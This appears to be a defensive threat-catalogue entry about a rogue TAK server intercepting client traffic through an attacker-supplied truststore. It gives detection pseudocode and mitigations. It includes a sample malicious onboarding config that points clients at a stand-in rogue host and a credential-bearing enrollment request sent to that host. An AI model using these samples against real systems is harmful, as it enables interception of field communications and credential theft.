---
id: TAK-PRV-003
title: Rogue Server Truststore MITM
tactic: Privilege Escalation / Credential Access
status: theoretical
coverage: both
position: P0
components: [ATAK-CIV, iTAK, WinTAK-CIV, TAK Server, OpenTAKServer, FreeTAKServer, taky, Marti, data-packages, enrollment]
civ_tooling: true
tooling: [openssl, mitmproxy, bettercap, pytak, takproto, curl]
detectability: medium
references:
  - "[OpenTAKServer security/Marti/Mission docs](https://docs.opentakserver.io/security.html)"
  - "[TAK Server (TAK-Product-Center)](https://github.com/TAK-Product-Center/Server)"
  - "[De-mystifying the TAK protocol (Ballantyne)](https://www.ballantyne.online/de-mystifying-the-tak-protocol/)"
  - "[pytak configuration](https://pytak.readthedocs.io/en/stable/configuration/)"
  - "[CoT Base-Event Schema XSD](https://github.com/deptofdefense/AndroidTacticalAssaultKit-CIV/blob/main/takcot/mitre/CoT%20Base-Event%20Schema%20%20(PUBLIC%20RELEASE).xsd)"
---

# TAK-PRV-003 — Rogue Server Truststore MITM

## Summary
An operator's client connects to what it believes is *the* TAK Server, but the TLS endpoint it trusts is the attacker's. Because the EUD was enrolled against a weak, self-signed, or attacker-supplied truststore — or it accepted a CA delivered inside a data package — a rogue server can sit in the middle of the CoT stream: it sees and rewrites the entire Common Operating Picture in transit, and at enrollment time it can harvest the client's credentials (username/password, soft-cert `.p12`, enrollment token). The operator's map looks normal and "secured by TLS," while a third party reads and steers it and walks away with material to impersonate the user later. This is the credential-access / privilege-escalation root that promotes an on-path adversary (P0) toward authenticated-client (P1) and beyond.

## Preconditions / Required access
- **Threat-model position P0 (on-path / RF).** The adversary must redirect or intercept the client's connection to the server endpoint — rogue AP, ARP/NDP or DNS spoof, a malicious data package that rewrites the server entry, or a QR/onboarding preset the victim is tricked into importing. No valid client cert is required *going in*; harvesting one is the goal.
- **A validation weakness on the client side.** One of: (a) the EUD trusts a self-signed or overly broad CA; (b) the truststore (`truststore-*.p12` / distributed CA bundle) was supplied by the attacker via a data package or onboarding QR; (c) the user clicks through a certificate warning; or (d) the deployment uses TAK's enrollment flow where the client trusts the server's CA on first contact (TOFU-style) without out-of-band verification.
- The hardened control this abuses is **mutual TLS on 8089** plus **cert-signing/enrollment on 8446**: mTLS authenticates the *connection*, but only if the client validates the *server* cert against a truststore it actually trusts. Break or supply that truststore and the channel is the attacker's.

## Attack
The abused trust assumption is **"the server my client talks to is authentic because TLS said so."** TAK's mutual-TLS model gives strong properties *if and only if* the client's truststore contains exactly the real server CA and validates the chain strictly. The civilian onboarding reality undercuts this: enrollment data packages bundle a CA/truststore, QR presets and hand-typed entries point the client at an IP:port, and self-hosted stacks (OpenTAKServer, FreeTAKServer, taky) routinely ship self-signed CAs for lab convenience. Any of these is an opportunity to substitute the attacker's CA — at which point the client happily completes a TLS handshake with a rogue endpoint and treats it as the COP.

Two payoffs flow from the same position:

- **MITM of the picture (8089 stream).** The rogue server terminates the client's TLS, re-originates to the real server (or simply impersonates it), and proxies CoT both ways. It now reads all PLI, GeoChat, `__group`, and `takv` device fingerprints, and can rewrite events in flight — shift a `point`, flip the affiliation char in `type` (e.g. `a-f-G` → `a-h-G`), forge `b-a-o-*` alerts, or drop/`t-x-d-d`-delete markers. Because CoT is last-write-wins per `uid`, a tampered event with the victim's own `uid` overwrites the legitimate one downstream.
- **Credential / cert harvest (8446 enrollment + 8080/8443 Marti).** During TAK's enrollment, the client presents a username/password to fetch its signed client cert and config. A rogue endpoint standing in for the cert-signing/enrollment service captures those credentials *and* whatever soft-cert material transits, then issues its own client cert (or relays the real one). The attacker now holds the means to authenticate as that EUD on the genuine server — promotion from P0 to a fully enrolled P1 identity (and, if an admin/mission-owner enrolls through it, higher). Reuse of the harvested `.p12` feeds [TAK-PER-001](../TAK-PER-001-rogue-cert-issuance/) (rogue cert issuance) / [TAK-DEC-001](../TAK-DEC-001-callsign-uid-impersonation/) (callsign/UID impersonation).

The whole technique hinges on truststore provenance, not on breaking crypto: nothing in the CoT/TAK trust model binds "this is the real server" to anything the user verified out of band.

### Illustrative artifact (lab-only, fabricated)
A fabricated enrollment data package (`config.pref`/preference snippet) that re-homes a client to the rogue endpoint and ships the attacker's CA, plus the credential-bearing enrollment request the client then makes. All values are obviously fake.

```xml
<!-- preference bundled in a malicious onboarding data package -->
<preference version="1">
  <entry key="connectString0" class="class java.lang.String">
    rogue-tak.invalid:8089:ssl</entry>           <!-- points client at attacker endpoint -->
  <entry key="caLocation0" class="class java.lang.String">
    cert/ROGUE-CA.p12</entry>                     <!-- attacker-supplied truststore -->
  <entry key="enrollForCertificateWithTrust0" class="class java.lang.Boolean">true</entry>
  <entry key="useAuth0" class="class java.lang.Boolean">true</entry>
</preference>
```

```http
POST /Marti/api/tls/signClient/v2?clientUid=ANDROID-deadbeef HTTP/1.1
Host: rogue-tak.invalid:8446
Authorization: Basic TEFCLUFMUEhBOmh1bnRlcjI=     # LAB-ALPHA creds, harvested by rogue endpoint
Content-Type: application/pkcs10
# CSR body -> rogue server signs (or relays) and learns username/password + UID
```

## Observable artifacts
Even though the rogue server tries to look like the real one, the redirection and the new trust material leave tracks across the client, the network, and the genuine server:

- **On the wire / network:** TLS handshakes from EUDs to **unexpected server IPs/ports** (8089 stream, 8446 cert-signing, 8443/8080 Marti) — a destination not in the approved server inventory. The presented **server-cert chain / issuer CA differs** from the known-good deployment CA (fingerprint/SPKI mismatch, self-signed issuer, unexpected CN/SAN). JA3S of the rogue listener (or of a `mitmproxy`/`pytak`-style proxy) deviates from the genuine TAK Server's TLS stack (theme **T9** network/transport fingerprinting). DNS answers for the server name resolving to a new address.
- **Server telemetry (genuine server):** the victim EUD's `uid`/CN **stops connecting directly** (its session goes quiet on `takserver-messaging.log`) while its events keep arriving *re-originated* through the proxy — a session/origin discontinuity. An **enrollment / cert-signing event for an unrecognized device or from a non-standard source** in `takserver-api.log` / cert-signing logs (or, if the rogue issues its own certs, no corresponding event at all on the real server — a gap). A burst of `signClient` activity, or the *same* `clientUid` enrolling twice.
- **Client / cross-source:** a **new or unknown CA appears in the distributed truststore** / a freshly imported `truststore-*.p12`; the device config now names a **non-standard server address** or a data package source outside the sanctioned onboarding channel. FIM on the client trust store and on any onboarding QR/data-package origin. Operators reporting a TLS warning they "clicked through."

## Detection (conceptual)
Detection layers **endpoint/CA allowlisting at the network edge**, **enrollment-event sanity at the server**, and **trust-store change detection on the client/onboarding plane**. Core logic: a TAK TLS connection is only trustworthy when its *destination* is an approved server and its *presented CA* is the one deployment CA; an enrollment is only trustworthy when it is for a known device through a sanctioned source. Anything else is a candidate rogue endpoint or credential-harvest. Reference themes: **T9** network/transport fingerprinting (JA3S + endpoint allowlist), **T7** mission/config/package change detection (FIM on truststores / onboarding packages), and **T1** cert↔callsign/UID/group binding (enrollment for a device the deployment does not know).

```
# 1) edge / client-telemetry view: did a client trust the wrong server?
on each observed TAK TLS handshake (client -> server):
    if dst (ip, port) not in APPROVED_SERVER_ENDPOINTS:        alert("client -> unexpected TAK endpoint", dst)
    if server_cert.issuer_spki != KNOWN_DEPLOYMENT_CA_SPKI:    alert("server cert not signed by deployment CA", dst)
    if server_cert.self_signed or server_cert.cn not in EXPECTED_SERVER_CNS:  score += 2
    if ja3s(handshake) not in KNOWN_TAKSERVER_JA3S:             score += 1   # proxy/injector fingerprint
    if score >= THRESHOLD: alert("candidate rogue TAK server / MITM", dst)

# 2) enrollment sanity at the genuine server (cert-signing logs)
on each signClient / enrollment event E:
    if E.clientUid not in KNOWN_DEVICE_INVENTORY:               alert("enrollment for unrecognized device", E)
    if E.source_addr not in SANCTIONED_ENROLLMENT_SOURCES:      score += 2
    if same clientUid enrolled within COOLDOWN:                 score += 2   # re-enroll / duplicate
    if score >= THRESHOLD: alert("suspicious enrollment", E)

# 3) trust-store / onboarding change detection (client + package plane)
on truststore_change or new_onboarding_package(P):
    new_cas = diff_CAs(current_truststore, baseline_truststore)
    if new_cas not empty:                                       alert("new/unknown CA in distributed truststore", new_cas)
    if package_source(P) not in SANCTIONED_ONBOARDING_SOURCES:  alert("enrollment from non-standard source", P)

# 4) session/origin discontinuity (the MITM tell)
if uid stops its direct mTLS session but its CoT keeps arriving via a different origin/proxy hop:
    alert("EUD events re-originated through proxy — possible MITM", uid)
```

**Confounders / false positives:** legitimate deployments add new servers, rotate CAs, and re-enroll devices (lost phone, cert expiry) — so endpoint, CA, and re-enrollment changes are normal *change-management events* and must be reconciled against an approved baseline rather than treated as malice outright. Self-hosted lab stacks (OpenTAKServer/FreeTAKServer/taky) ship self-signed CAs by design, so the self-signed signal is only meaningful relative to *this* deployment's expected CA. JA3S baselines drift across server/client versions and TLS-library upgrades. NAT/load-balancer/VPN egress can make a genuine server appear at an unexpected address; reconcile against the real inventory before alerting.

## Mitigations / hardening
- **Pin the deployment CA and verify out of band.** Distribute the real truststore through a trusted channel and have clients validate the server cert strictly against it; never click through TLS warnings. Where supported, pin the server CA/SPKI so a substituted CA fails the handshake.
- **Treat onboarding packages and QR presets as privileged.** Source enrollment data packages only from a sanctioned channel; FIM and review any package that ships a CA/truststore or rewrites the server `connectString`. (Sibling surface: [TAK-PER-002](../TAK-PER-002-malicious-datapackage-push/) malicious datapackage push.)
- **Allowlist server endpoints at the network layer.** Constrain EUD egress to the known server IP:ports (8089/8443/8446); alert on TAK-looking TLS to anything else. DNSSEC / static server entries reduce redirection.
- **Watch enrollment tightly.** Maintain a device inventory, restrict cert-signing to a sanctioned source address, alert on unrecognized `clientUid`s and rapid re-enrollment, and prefer short-lived creds so harvested passwords age out.
- **Monitor for session/origin discontinuity and JA3S drift** between genuine clients and proxy/injector tooling on 8089.
- **Disable plaintext inputs** so there is no easy downgrade target alongside the rogue-TLS path (relates to [TAK-COL-003](../TAK-COL-003-cleartext-cot-interception/), [TAK-EVA-003](../TAK-EVA-003-connector-hardening-downgrade/)).

## Notes & open questions
- Credential/cert-access root that feeds [TAK-PER-001](../TAK-PER-001-rogue-cert-issuance/) (rogue cert issuance) and [TAK-DEC-001](../TAK-DEC-001-callsign-uid-impersonation/) (callsign/UID impersonation): once the rogue server harvests a `.p12` or password, the attacker re-enters as a legitimate P1. The MITM-of-picture half overlaps [TAK-COL-003](../TAK-COL-003-cleartext-cot-interception/) (cleartext interception) but here the channel *looks* encrypted — the weakness is truststore provenance, not missing TLS.
- Delivery vector relates to [TAK-PER-002](../TAK-PER-002-malicious-datapackage-push/) (malicious datapackage push) and [TAK-CMD-001](../TAK-CMD-001-rogue-relay-server/) (rogue relay server): a poisoned onboarding package or a rogue relay is the practical way to install the attacker CA. Discovery precursor: [TAK-DIS-002](../TAK-DIS-002-exposed-server-datapackage-discovery/) (exposed-server datapackage discovery) can hand an attacker the onboarding material to mimic.
- Open question: there is no public corpus of TAK Server JA3S fingerprints across versions, so the transport-fingerprint signal is heuristic and deployment-specific; building a per-version baseline (genuine server vs. mitmproxy/pytak/goatak) is the practical gap.
- Open question: TOFU-style first-contact enrollment is convenient but unverifiable without an out-of-band CA fingerprint check; how to make strict CA verification the civilian-onboarding default without breaking lab usability is unresolved.
